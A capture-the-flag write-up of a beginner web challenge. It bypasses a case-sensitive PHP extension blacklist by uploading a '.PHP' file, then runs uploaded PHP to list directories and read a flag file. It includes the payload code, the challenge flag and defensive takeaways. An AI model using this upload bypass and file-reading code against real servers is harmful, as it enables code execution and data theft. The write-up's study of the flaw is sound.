# OWASP Level 0x12 – Secure Storage Drive v2

**Category:** Web  
**Vulnerability:** Unrestricted File Upload – Case-Sensitive Extension Filter Bypass  
**CWE:** CWE-434 – Unrestricted Upload of File with Dangerous Type  
**Difficulty:** Beginner

## 1. Overview

This challenge was an updated version of Level 0x11. The developer had introduced an extension blacklist to prevent users from uploading PHP files.

My objective was to inspect the new validation mechanism and find a way around it.

## 2. Inspecting the Source Code

The important part of the source code was:

```php
$ext = pathinfo($name)['extension'];

if (in_array($ext, [
    'php', 'php2', 'php3', 'php4', 'php5',
    'php6', 'php7', 'phps', 'pht', 'phtm',
    'phtml', 'pgif', 'shtml', 'htaccess',
    'phar', 'inc'
])) {
    $ext = 'png';
}
```

The application checked the uploaded file's extension against a blacklist. If it matched, the extension was changed to `.png`.

However, the extension was not converted to lowercase before the comparison.

Since PHP's `in_array()` performs case-sensitive comparisons by default, this looked like a possible bypass.

## 3. Testing the Upload

I first uploaded `test.txt`, which worked normally.

Then I uploaded `test.php` containing:

```php
<?php
echo "PHP_EXECUTION_TEST";
?>
```

The application changed its extension to `.png`. Opening the generated link showed a broken image icon because the contents were still PHP code, not a valid PNG image.

## 4. Bypassing the Blacklist

I changed the filename from `test.php` to `test.PHP`, keeping the PHP code unchanged.

This time, the application did not change the extension.

The generated file retained `.PHP`, and opening its URL displayed:

```text
PHP_EXECUTION_TEST
```

This confirmed that the server executed the uploaded PHP code.

**Why did it work?**

The blacklist checked for lowercase `php`, but `.PHP` did not match because the comparison was case-sensitive.

The web server, independently, recognized the uppercase extension as PHP and executed the file.

## 5. Finding the Flag

Since I could execute PHP code on the server, I used a small script to identify the uploaded file's directory.

I created `inspect.PHP`:

```php
<?php
echo __DIR__;
?>
```

After uploading it, the output showed the directory:

```text
/var/www/localhost/htdocs/images
```

I then used `scandir()` and `dirname()` to inspect the parent directories and search for a file containing `flag` in its name.

The search revealed:

```text
/var/www/localhost/htdocs/flag.php
```

Next, I created `read.PHP`:

```php
<?php
echo file_get_contents('/var/www/localhost/htdocs/flag.php');
?>
```

After uploading it and opening the generated URL, the page appeared blank. However, inspecting the page source revealed the PHP file's contents:

```php
<?php
    $flag="oswap{72a84b9e2836332a9d671a635e0290a4}";
?>
```

## 6. Flag

```text
oswap{72a84b9e2836332a9d671a635e0290a4}
```

## 7. Vulnerability Explanation

The application attempted to block dangerous file uploads using an extension blacklist. However, it failed to normalize the extension before checking it.

Uploading `.PHP` instead of `.php` bypassed the case-sensitive comparison.

Since the web server still recognized `.PHP` as an executable PHP file, I could execute arbitrary PHP code through the uploaded file.

This allowed me to inspect server directories and read the flag file.

## 8. Key Takeaways

- Extension blacklists can be bypassed if input is not normalized.
- File extensions should be normalized before validation.
- An allowlist of permitted file types is safer than a blacklist.
- Uploaded files should be stored outside executable web directories.
- File uploads should never be trusted based only on their filename or extension.
